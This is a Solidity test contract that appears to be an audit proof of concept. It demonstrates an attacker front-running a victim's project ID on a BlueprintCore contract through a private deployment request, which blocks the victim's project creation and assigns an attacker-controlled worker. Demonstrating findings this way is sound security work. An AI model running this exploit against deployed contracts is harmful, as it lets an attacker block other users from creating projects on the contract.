// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_128_L00_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA77AC);
    address internal constant VICTIM = address(0xB0B);
    address internal constant ATTACKER_WORKER = address(0xBAD);

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pidA = bytes32(uint256(1));
        bytes32 pidB = bytes32(uint256(2));

        // Baseline: victim can create a project normally.
        vm.prank(VICTIM);
        bool okBefore = _probe(
            "victimCreateProject",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequest,
                (pidA, "proposal", "server")
            )
        );
        assertTrue(okBefore, "baseline victim project creation failed");

        // Attacker front-runs victim's intended projectId with a private deployment request.
        vm.prank(ATTACKER);
        blueprint.createProjectIDAndPrivateDeploymentRequest(
            pidB,
            "attackerProposal",
            ATTACKER_WORKER,
            "attackerServer"
        );

        // Victim's fresh project creation for pidB is now blocked.
        vm.prank(VICTIM);
        bool okAfter = _probe(
            "victimCreateProject",
            address(blueprint),
            abi.encodeCall(
                BlueprintCore.createProjectIDAndProposalRequest,
                (pidB, "proposal", "server")
            )
        );
        assertFalse(okAfter, "victim project creation was not blocked");

        // Confirm the attacker's deployment request was accepted with attacker-controlled worker.
        bytes32 reqId = blueprint.getLatestDeploymentRequestID(ATTACKER);
        (BlueprintCore.Status status, address worker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(uint256(status), uint256(BlueprintCore.Status.Pickup), "attacker deployment not accepted");
        assertEq(worker, ATTACKER_WORKER, "attacker worker not assigned");
    }
}
